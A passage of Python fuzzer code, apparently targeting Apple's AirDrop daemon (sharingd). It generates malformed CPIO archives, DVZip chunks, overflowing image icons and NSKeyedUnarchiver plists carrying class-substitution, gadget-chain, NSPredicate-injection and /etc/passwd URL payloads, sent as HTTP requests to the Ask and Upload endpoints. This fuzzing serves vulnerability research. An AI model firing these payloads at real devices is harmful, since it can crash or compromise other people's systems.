            inp.raw_bytes = req

        return inp

    # ── CPIO Archive Attacks ──────────────────────────────────

    def _strat_cpio_size_oob(self, inp: AirDropInput) -> AirDropInput:
        """CPIO entry with file size larger than actual data → heap OOB read."""
        fname = getattr(inp, 'filename', 'test.txt') or 'test.txt'
        fdata = getattr(inp, 'file_content', b'test') or b'test'
        
        # Build CPIO with oversized file size field
        oversize = random.choice([
            len(fdata) + 0x100,
            len(fdata) + 0x10000,
            0x7FFFFFFF,
            0xFFFFFFFF & 0o77777777777,  # max octal in 11 chars
        ])
        
        raw_cpio = self._odc_entry(".", b"", 0o40755, fsize_override=None)
        raw_cpio += self._odc_entry(f"./{fname}", fdata, 0o100644, fsize_override=oversize)
        raw_cpio += self._odc_entry("TRAILER!!!", b"", 0, fsize_override=0)
        
        from ..protocol.encoder import dvzip_compress
        inp.dvzip_raw = dvzip_compress(raw_cpio)
        inp.endpoint = "Upload"
        inp.raw_bytes = None  # Force re-encoding
        return inp

    def _strat_cpio_name_overflow(self, inp: AirDropInput) -> AirDropInput:
        """CPIO entry with namesize mismatch → buffer overread on filename."""
        fname = getattr(inp, 'filename', 'test.txt') or 'test.txt'
        fdata = getattr(inp, 'file_content', b'test') or b'test'

        attack = random.choice([
            "namesize_zero",     # namesize=0 but name present
            "namesize_huge",     # namesize >> actual name
            "namesize_one",      # namesize=1 (just null)
            "name_no_null",      # name without null terminator
            "name_embedded_null",# null in middle of name
        ])

        if attack == "namesize_zero":
            raw = self._odc_entry(".", b"", 0o40755)
            raw += self._odc_entry_raw(f"./{fname}\x00".encode(), fdata, 0o100644, 
                                        namesize_override=0)
            raw += self._odc_entry("TRAILER!!!", b"", 0)
        elif attack == "namesize_huge":
            raw = self._odc_entry(".", b"", 0o40755)
            raw += self._odc_entry_raw(f"./{fname}\x00".encode(), fdata, 0o100644,
                                        namesize_override=0xFFFF)
            raw += self._odc_entry("TRAILER!!!", b"", 0)
        elif attack == "namesize_one":
            raw = self._odc_entry(".", b"", 0o40755)
            raw += self._odc_entry_raw(f"./{fname}\x00".encode(), fdata, 0o100644,
                                        namesize_override=1)
            raw += self._odc_entry("TRAILER!!!", b"", 0)
        elif attack == "name_no_null":
            raw = self._odc_entry(".", b"", 0o40755)
            # Name without null terminator — strlen keeps reading
            name_bytes = f"./{fname}".encode()  # no \x00
            raw += self._odc_entry_raw(name_bytes, fdata, 0o100644,
                                        namesize_override=len(name_bytes))
            raw += self._odc_entry("TRAILER!!!", b"", 0)
        else:  # name_embedded_null
            raw = self._odc_entry(".", b"", 0o40755)
            raw += self._odc_entry(f"./\x00{fname}", fdata, 0o100644)
            raw += self._odc_entry("TRAILER!!!", b"", 0)

        from ..protocol.encoder import dvzip_compress
        inp.dvzip_raw = dvzip_compress(raw)
        inp.endpoint = "Upload"
        inp.raw_bytes = None
        return inp

    def _strat_cpio_inode_uaf(self, inp: AirDropInput) -> AirDropInput:
        """CPIO entries sharing inodes + hardlinks → potential use-after-free.
        
        When two entries share the same inode, CPIO extractors may create
        a hardlink. If the first file is freed while the second still
        references it, we get a use-after-free.
        """
        fname = getattr(inp, 'filename', 'test.txt') or 'test.txt'
        fdata = getattr(inp, 'file_content', b'test') or b'test'
        
        shared_ino = random.randint(100, 999)
        
        raw = self._odc_entry(".", b"", 0o40755, ino=1)
        # First file with data
        raw += self._odc_entry_full(f"./{fname}", fdata, 0o100644, 
                                     ino=shared_ino, nlink=2)
        # Second file (hardlink) — same inode, different name, no data
        raw += self._odc_entry_full(f"./link_{fname}", b"", 0o100644,
                                     ino=shared_ino, nlink=2)
        # Third file — different inode, but references same data pattern
        raw += self._odc_entry_full(f"./extra_{fname}", fdata + b"\xff" * 100, 
                                     0o100644, ino=shared_ino + 1, nlink=1)
        raw += self._odc_entry("TRAILER!!!", b"", 0)

        from ..protocol.encoder import dvzip_compress
        inp.dvzip_raw = dvzip_compress(raw)
        inp.endpoint = "Upload"
        inp.raw_bytes = None
        return inp

    # ── DVZip Attacks ─────────────────────────────────────────

    def _strat_dvzip_chunk_overflow(self, inp: AirDropInput) -> AirDropInput:
        """DVZip chunk with length causing integer overflow.
        
        DVZip format: [4-byte BE length][zlib data] per chunk.
        If chunk length is near INT32_MAX/UINT32_MAX, the allocation
        or copy can overflow.
        """
        fname = getattr(inp, 'filename', 'test.txt') or 'test.txt'
        fdata = getattr(inp, 'file_content', b'test') or b'test'
        
        from ..protocol.encoder import build_cpio
        cpio_data = build_cpio(fname, fdata)
        compressed = zlib.compress(cpio_data, 6)
        
        attack = random.choice([
            "uint32_max",      # 0xFFFFFFFF length
            "int32_max",       # 0x7FFFFFFF length
            "int32_min",       # 0x80000000 length (negative as signed)
            "zero_length",     # 0 length chunk
            "sum_overflow",    # Two chunks whose lengths sum to overflow
            "huge_then_small", # First chunk huge, second normal
        ])

        if attack == "uint32_max":
            dvz = struct.pack(">I", 0xFFFFFFFF) + compressed
        elif attack == "int32_max":
            dvz = struct.pack(">I", 0x7FFFFFFF) + compressed
        elif attack == "int32_min":
            dvz = struct.pack(">I", 0x80000000) + compressed
        elif attack == "zero_length":
            dvz = struct.pack(">I", 0) + compressed
        elif attack == "sum_overflow":
            dvz = (struct.pack(">I", 0x7FFFFFFF) + compressed[:16] +
                   struct.pack(">I", 0x7FFFFFFF) + compressed[16:])
        else:  # huge_then_small
            dvz = (struct.pack(">I", 0xFFFFFFF0) + compressed[:8] +
                   struct.pack(">I", len(compressed)) + compressed)

        inp.dvzip_raw = dvz
        inp.endpoint = "Upload"
        inp.raw_bytes = None
        return inp

    def _strat_dvzip_decompress_uaf(self, inp: AirDropInput) -> AirDropInput:
        """DVZip with truncated/corrupted zlib data → use-after-uninitialized.
        
        If zlib inflate fails partway through, the output buffer may
        contain partially written data. If the caller uses the buffer
        without checking the return code, it processes uninitialized memory.
        """
        fname = getattr(inp, 'filename', 'test.txt') or 'test.txt'
        fdata = getattr(inp, 'file_content', b'test') or b'test'
        
        from ..protocol.encoder import build_cpio
        cpio_data = build_cpio(fname, fdata)
        compressed = zlib.compress(cpio_data, 6)
        
        attack = random.choice([
            "truncated",         # Cut compressed data short
            "corrupted_mid",     # Corrupt bytes in middle
            "wrong_checksum",    # Corrupt Adler32 checksum
            "wrong_header",      # Invalid zlib header
            "double_stream",     # Two zlib streams concatenated
        ])

        if attack == "truncated":
            cut = random.randint(2, max(3, len(compressed) // 2))
            bad_compressed = compressed[:cut]
        elif attack == "corrupted_mid":
            bad_compressed = bytearray(compressed)
            mid = len(bad_compressed) // 2
            for i in range(min(8, len(bad_compressed) - mid)):
                bad_compressed[mid + i] ^= 0xFF
            bad_compressed = bytes(bad_compressed)
        elif attack == "wrong_checksum":
            bad_compressed = bytearray(compressed)
            if len(bad_compressed) >= 4:
                bad_compressed[-4:] = b"\xff\xff\xff\xff"
            bad_compressed = bytes(bad_compressed)
        elif attack == "wrong_header":
            bad_compressed = b"\x00\x00" + compressed[2:]
        else:  # double_stream
            bad_compressed = compressed + compressed

        dvz = struct.pack(">I", len(bad_compressed)) + bad_compressed
        inp.dvzip_raw = dvz
        inp.endpoint = "Upload"
        inp.raw_bytes = None
        return inp

    # ── Icon/Image Attacks (Ask endpoint) ─────────────────────

    def _strat_icon_heap_overflow(self, inp: AirDropInput) -> AirDropInput:
        """Malformed image data in FileIcon field → heap overflow in decoder.
        
        sharingd processes FileIcon/SmallFileIcon with image decoders.
        Corrupted image headers can trigger heap overflows in ImageIO.
        """
        attack = random.choice([
            "png_ihdr_overflow",    # PNG with huge dimensions
            "jpeg_sos_overflow",    # JPEG with corrupted SOS marker
            "tiff_ifd_overflow",    # TIFF with huge IFD count
            "bmp_infoheader_overflow",  # BMP with negative dimensions
            "gif_lzw_overflow",     # GIF with corrupted LZW data
        ])

        if attack == "png_ihdr_overflow":
            img = (
                b"\x89PNG\r\n\x1a\n"
                b"\x00\x00\x00\rIHDR"
                + struct.pack(">II", 0x7FFFFFFF, 0x7FFFFFFF)  # width, height
                + b"\x08\x06\x00\x00\x00"  # 32-bit RGBA
                + b"\x00\x00\x00\x00"        # CRC (invalid)
                + b"\x00\x00\x00\x01IDAT"
                + b"\x00"                     # Minimal IDAT
                + b"\x00\x00\x00\x00"        # CRC
                + b"\x00\x00\x00\x00IEND"
                + b"\xae\x42\x60\x82"
            )
        elif attack == "jpeg_sos_overflow":
            img = (
                b"\xff\xd8"                  # SOI
                b"\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00"
                b"\xff\xc0\x00\x11\x08"      # SOF0
                + struct.pack(">HH", 0xFFFF, 0xFFFF)  # height, width
                + b"\x03"                     # 3 components
                + b"\x01\x11\x00\x02\x11\x01\x03\x11\x01"
                b"\xff\xda\x00\x0c\x03\x01\x00\x02\x11\x03\x11\x00\x3f\x00"
                + b"\xff" * 1000             # Scan data overflow
                + b"\xff\xd9"
            )
        elif attack == "tiff_ifd_overflow":
            # Little-endian TIFF with huge IFD entry count
            img = (
                b"II\x2a\x00\x08\x00\x00\x00"  # TIFF LE header
                + struct.pack("<H", 0xFFFF)       # IFD count = 65535
                + b"\x00" * 1000                  # Fake IFD entries
            )
        elif attack == "bmp_infoheader_overflow":
            img = (
                b"BM"
                + struct.pack("<I", 100)      # file size
                + b"\x00\x00\x00\x00"        # reserved
                + struct.pack("<I", 54)       # pixel data offset
                + struct.pack("<I", 40)       # info header size
                + struct.pack("<i", -1)       # width (negative!)
                + struct.pack("<i", 0x7FFFFFFF)  # height (huge)
                + b"\x01\x00\x18\x00"        # planes, bpp
                + b"\x00" * 24               # rest of header
                + b"\xff" * 100              # pixel data
            )
        else:  # gif_lzw_overflow
            img = (
                b"GIF89a"
                + struct.pack("<HH", 0xFFFF, 0xFFFF)  # width, height
                + b"\xf7\x00\x00"            # GCT flag, BG, aspect
                + b"\x00" * (256 * 3)        # Global color table
                + b"\x2c"                     # Image descriptor
                + struct.pack("<HHHH", 0, 0, 0xFFFF, 0xFFFF)
                + b"\x00\x08"                # LZW min code size
                + b"\xff" + b"\x00" * 255    # Sub-block (255 bytes)
                + b"\x00\x3b"               # Block terminator + trailer
            )

        inp.plist_data = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        inp.plist_data["FileIcon"] = img
        inp.plist_data["SmallFileIcon"] = img
        inp.plist_data.setdefault("SenderComputerName", "Mac")
        inp.plist_data.setdefault("BundleID", "com.apple.finder")
        if "Files" not in inp.plist_data:
            inp.plist_data["Files"] = [{"FileName": "test.png", "FileType": "public.image",
                                         "FileSize": 100, "FileBomPath": "./test.png",
                                         "FileIsDirectory": False}]
        inp.endpoint = "Ask"
        return inp

    def _strat_icon_integer_overflow(self, inp: AirDropInput) -> AirDropInput:
        """Image with dimensions causing integer overflow in size calculation.
        
        width * height * bytes_per_pixel can overflow, causing a small
        heap allocation followed by a large memcpy → heap overflow.
        """
        # PNG with specific dimensions that cause width*height*4 overflow
        # 0x40000001 * 4 = 0x100000004 → wraps to 4 on 32-bit
        w = random.choice([0x40000001, 0x20000001, 0x10000001, 0xB504F334])
        h = random.choice([4, 2, 8, 3])
        
        img = (
            b"\x89PNG\r\n\x1a\n"
            b"\x00\x00\x00\rIHDR"
            + struct.pack(">II", w, h)
            + b"\x08\x06\x00\x00\x00"  # 32-bit RGBA
            + b"\x00\x00\x00\x00"       # CRC
            # Minimal IDAT with some data to trigger decompression
            + b"\x00\x00\x01\x00IDAT"
            + zlib.compress(b"\x00" + b"\xff" * (min(w, 64) * 4)) * 1
            + b"\x00\x00\x00\x00"
            + b"\x00\x00\x00\x00IEND\xae\x42\x60\x82"
        )
        
        inp.plist_data = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        inp.plist_data["FileIcon"] = img
        inp.plist_data.setdefault("SenderComputerName", "Mac")
        inp.plist_data.setdefault("BundleID", "com.apple.finder")
        if "Files" not in inp.plist_data:
            inp.plist_data["Files"] = [{"FileName": "a.png", "FileType": "public.png",
                                        "FileSize": 100, "FileBomPath": "./a.png",
                                        "FileIsDirectory": False}]
        if "TransferID" not in inp.plist_data:
            import uuid
            inp.plist_data["TransferID"] = {"id": str(uuid.uuid4()).upper()}
            inp.plist_data["TransferType"] = {"files": {}}
            inp.plist_data["Items"] = []
        inp.endpoint = "Ask"
        return inp

    def _strat_plist_nskeyed_deser(self, inp: AirDropInput) -> AirDropInput:
        """Craft a binary plist that exploits NSKeyedUnarchiver deserialization.
        
        NSKeyedUnarchiver processes the $archiver/$objects/$top pattern.
        Type confusion via $classname substitution can trigger memory
        corruption when the wrong initializer is called on deserialized data.
        
        V19: Enhanced with sharingd-specific classes, gadget chains,
        predicate injection, and more sophisticated object graph attacks.
        """
        attack = random.choice([
            "class_substitution",     # Replace $classname with dangerous class
            "class_substitution_sf",  # V19: sharingd-specific class confusion
            "circular_reference",     # $objects reference creates cycle
            "object_count_bomb",      # Huge $objects array
            "type_remap",             # Remap string UID to data
            "uid_oob",               # V19: UID pointing past $objects array
            "nested_containers",      # V19: deeply nested dicts/arrays
            "predicate_injection",    # V19: NSPredicate format string injection
            "gadget_chain",           # V19: multi-hop class instantiation chain
            "malformed_class_meta",   # V19: corrupt $classname/$classes structure
        ])

        if attack == "class_substitution":
            # NSKeyedArchiver format with dangerous class names
            dangerous_class = random.choice([
                "NSConcreteTask", "NSConnection", "NSFileManager",
                "NSMutableDictionary", "NSCoder", "NSPort",
                "NSKeyedUnarchiver", "OS_dispatch_source",
            ])
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},  # UID reference
                "$objects": [
                    "$null",
                    {
                        "$class": 2,
                        "NS.data": b"\xff" * 100,
                    },
                    {
                        "$classname": dangerous_class,
                        "$classes": [dangerous_class, "NSObject"],
                    },
                ],
            }
        elif attack == "class_substitution_sf":
            # V19: Use actual sharingd/SharingFramework class names
            # These are real classes sharingd uses for AirDrop transfer
            sf_class = random.choice([
                "SFAirDropTransferMetaData",
                "SFAirDropOperation",
                "SFAirDropTransferInfo",
                "SDBonjourBrowser",
                "SDStatusMonitor",
                "SDAirDropConnection",
                "SDPairedDeviceStore",
                "SFNode",
                "SFOperation",
                "SFTransferItem",
            ])
            # Substitute a different class where sharingd expects SFAirDropTransferMetaData
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {
                        "$class": 2,
                        # Provide data that looks valid for one class but
                        # gets deserialized as another → type confusion
                        "SenderComputerName": "Fuzz",
                        "SenderModelName": "MacBookPro",
                        "BundleID": "com.apple.finder",
                        "NS.data": b"\x00" * random.randint(50, 5000),
                    },
                    {
                        "$classname": sf_class,
                        "$classes": [sf_class, "NSObject"],
                    },
                ],
            }
        elif attack == "circular_reference":
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {"$class": 3, "key": 2},   # obj1 refs obj2
                    {"$class": 3, "key": 1},   # obj2 refs obj1 (cycle!)
                    {"$classname": "NSDictionary", "$classes": ["NSDictionary", "NSObject"]},
                ],
            }
        elif attack == "object_count_bomb":
            obj_count = random.choice([1000, 10000])
            objects = ["$null"]
            for i in range(obj_count):
                objects.append({"$class": obj_count + 1, f"k{i}": i})
            objects.append({"$classname": "NSDictionary", 
                           "$classes": ["NSDictionary", "NSObject"]})
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": objects,
            }
        elif attack == "uid_oob":
            # V19: UID that points past the end of $objects array
            oob_uid = random.choice([99, 255, 0xFFFF, 0x7FFFFFFF])
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {
                        "$class": oob_uid,  # WAY past end of $objects
                        "NS.data": b"\x41" * 256,
                    },
                    {"$classname": "NSDictionary", "$classes": ["NSDictionary", "NSObject"]},
                ],
            }
        elif attack == "nested_containers":
            # V19: Deeply nested NSDictionary → stack exhaustion during deserialization
            depth = random.choice([50, 100, 200, 500])
            objects = ["$null"]
            class_uid = depth + 1
            for i in range(depth):
                next_ref = i + 2 if i + 2 <= depth else 0
                objects.append({"$class": class_uid, "nested": next_ref})
            objects.append({"$classname": "NSDictionary", 
                           "$classes": ["NSDictionary", "NSObject"]})
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": objects,
            }
        elif attack == "predicate_injection":
            # V19: NSPredicate in keyed archive — format string attack
            # If sharingd deserializes an NSPredicate, the format string
            # is evaluated, potentially calling arbitrary selectors
            predicate_fmt = random.choice([
                "SELF == %@",
                "FUNCTION('NSFileManager', 'defaultManager')",
                "CAST(SELF, 'NSMutableString').appendString:('PWNED')",
                "SUBQUERY(SELF, $x, $x.class == 'NSFileManager').@count > 0",
            ])
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {
                        "$class": 2,
                        "NS.predicateFormat": predicate_fmt,
                    },
                    {
                        "$classname": "NSPredicate",
                        "$classes": ["NSPredicate", "NSObject"],
                    },
                ],
            }
        elif attack == "gadget_chain":
            # V19: Multi-hop gadget — object1 references object2 which references object3
            # First object is what sharingd expects (SFAirDropTransferMetaData)
            # but an inner field points to a different class entirely
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    # Hop 1: looks like valid AirDrop metadata
                    {
                        "$class": 5,
                        "SenderComputerName": 2,  # UID→hop2
                        "SenderModelName": "Mac",
                        "Files": 3,               # UID→hop3
                    },
                    # Hop 2: NSMutableString instead of NSString
                    {
                        "$class": 6,
                        "NS.string": "A" * 10000,
                    },
                    # Hop 3: NSMutableArray with bad inner refs
                    {
                        "$class": 7,
                        "NS.objects": [4],  # ref to hop4
                    },
                    # Hop 4: file URL — could confuse file operations
                    {
                        "$class": 8,
                        "NS.relative": "file:///etc/passwd",
                        "NS.base": 0,
                    },
                    # Class descriptors
                    {"$classname": "NSDictionary", "$classes": ["NSDictionary", "NSObject"]},
                    {"$classname": "NSMutableString", "$classes": ["NSMutableString", "NSString", "NSObject"]},
                    {"$classname": "NSMutableArray", "$classes": ["NSMutableArray", "NSArray", "NSObject"]},
                    {"$classname": "NSURL", "$classes": ["NSURL", "NSObject"]},
                ],
            }
        elif attack == "malformed_class_meta":
            # V19: Corrupt the class descriptor itself
            variant = random.choice(["empty_classname", "huge_classname",
                                    "missing_classes", "null_classname"])
            if variant == "empty_classname":
                cls_meta = {"$classname": "", "$classes": [""]}
            elif variant == "huge_classname":
                cls_meta = {"$classname": "A" * 100000, 
                           "$classes": ["A" * 100000, "NSObject"]}
            elif variant == "missing_classes":
                cls_meta = {"$classname": "NSDictionary"}  # no $classes key
            else:  # null_classname
                cls_meta = {"$classname": None, "$classes": [None]}
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {"$class": 2, "NS.data": b"\xff" * 64},
                    cls_meta,
                ],
            }
        else:  # type_remap
            keyed_plist = {
                "$archiver": "NSKeyedArchiver",
                "$version": 100000,
                "$top": {"root": 1},
                "$objects": [
                    "$null",
                    {
                        "$class": 2,
                        "NS.string": b"\xff\xfe" + b"\x00\x41" * 10000,  # malformed UTF-16
                    },
                    {"$classname": "NSString", "$classes": ["NSString", "NSObject"]},
                ],
            }

        # Encode as bplist and wrap in HTTP
        try:
            raw = plistlib.dumps(keyed_plist, fmt=plistlib.FMT_BINARY)
        except Exception:
            raw = plistlib.dumps({"SenderComputerName": "Mac"}, fmt=plistlib.FMT_BINARY)

        inp.raw_bytes = self._wrap_http(inp.endpoint, raw)
        return inp

    def _strat_filesize_integer_overflow(self, inp: AirDropInput) -> AirDropInput:
        """FileSize/TotalBytes values that cause integer overflow in allocation.
        
        thereIsEnoughFreeSpace() computes: totalBytes + 0x1400000 (20MB)
        If totalBytes is near UINT64_MAX, the sum wraps to a small value.
        This bypasses the free space check, and later the actual file
        allocation uses totalBytes for malloc() → potential heap overflow.
        """
        import uuid
        overflow_values = [
            0xFFFFFFFFFEC00000,                # + 0x1400000 = exactly 0
            0xFFFFFFFFFFFFFFFF,                # UINT64_MAX
            0x7FFFFFFFFFFFFFFF,                # INT64_MAX
            0x8000000000000000,                # INT64_MIN as unsigned
            -1,                                 # Negative (if stored as signed)
            -0x1400001,                         # + 0x1400000 = -1
            0xFFFFFFFF,                         # UINT32_MAX
            0x7FFFFFFF,                         # INT32_MAX
        ]
        
        val = random.choice(overflow_values)
        tid = str(uuid.uuid4()).upper()
        
        inp.plist_data = {
            "TransferID": {"id": tid},
            "TransferType": {"files": {}},
            "SenderComputerName": "Mac",
            "BundleID": "com.apple.finder",
            "ConvertMediaFormats": False,
            "TotalBytes": val,
            "Files": [{
                "FileName": "overflow.bin",
                "FileType": "public.data",
                "FileSize": val,
                "FileBomPath": "./overflow.bin",
                "FileIsDirectory": False,
            }],
            "Items": [],
        }
        inp.endpoint = "Ask"
        return inp

    # ── Helper methods ────────────────────────────────────────

    def _wrap_http(self, endpoint: str, body: bytes) -> bytes:
        """Wrap body in a valid HTTP POST request."""
        path = f"/{endpoint}"
        req = f"POST {path} HTTP/1.1\r\n".encode()
        req += b"Host: localhost\r\n"
        req += f"Content-Length: {len(body)}\r\n".encode()
        req += b"Content-Type: application/octet-stream\r\n"
        req += b"Connection: close\r\n"
        req += b"\r\n"
        req += body
        return req

    def _encode_body(self, inp: AirDropInput) -> bytes:
        """Encode plist data to binary."""
        pdata = inp.plist_data if isinstance(inp.plist_data, dict) else {}
        try:
            return plistlib.dumps(pdata, fmt=plistlib.FMT_BINARY)
        except Exception:
            return plistlib.dumps({}, fmt=plistlib.FMT_BINARY)

    def _der_tlv(self, tag: int, value: bytes, length_override: int = None) -> bytes:
        """Build a DER TLV element, optionally with a wrong length."""
        ln = length_override if length_override is not None else len(value)
        if ln < 0x80:
            length_bytes = bytes([ln])
        elif ln < 0x100:
            length_bytes = bytes([0x81, ln & 0xFF])
        elif ln < 0x10000:
            length_bytes = bytes([0x82, (ln >> 8) & 0xFF, ln & 0xFF])
        elif ln < 0x1000000:
            length_bytes = bytes([0x83, (ln >> 16) & 0xFF, (ln >> 8) & 0xFF, ln & 0xFF])
        else:
            length_bytes = bytes([0x84, (ln >> 24) & 0xFF, (ln >> 16) & 0xFF,
                                  (ln >> 8) & 0xFF, ln & 0xFF])
        return bytes([tag]) + length_bytes + value

    def _odc_entry(self, name: str, data: bytes, mode: int,
                   ino: int = 1, fsize_override: int = None) -> bytes:
        """Build a CPIO odc entry."""
        nb = name.encode("utf-8") + b"\x00" if isinstance(name, str) else name + b"\x00"
        fs = fsize_override if fsize_override is not None else len(data)
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % ino + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % 1
            + b"%06o" % 0 + b"%011o" % 0
            + b"%06o" % len(nb) + b"%011o" % (fs & 0o77777777777)
        ) + nb + data

    def _odc_entry_raw(self, name_bytes: bytes, data: bytes, mode: int,
                       namesize_override: int = None, ino: int = 1) -> bytes:
        """Build CPIO odc entry with raw name bytes and optional namesize override."""
        ns = namesize_override if namesize_override is not None else len(name_bytes)
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % ino + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % 1
            + b"%06o" % 0 + b"%011o" % 0
            + b"%06o" % (ns & 0o777777) + b"%011o" % len(data)
        ) + name_bytes + data

    def _odc_entry_full(self, name: str, data: bytes, mode: int,
                        ino: int = 1, nlink: int = 1) -> bytes:
        """Build CPIO odc entry with full control of nlink."""
        nb = name.encode("utf-8") + b"\x00"
        return (
            b"070707"
            + b"%06o" % 0 + b"%06o" % ino + b"%06o" % mode
            + b"%06o" % 501 + b"%06o" % 20 + b"%06o" % nlink
            + b"%06o" % 0 + b"%011o" % 0
            + b"%06o" % len(nb) + b"%011o" % len(data)
        ) + nb + data
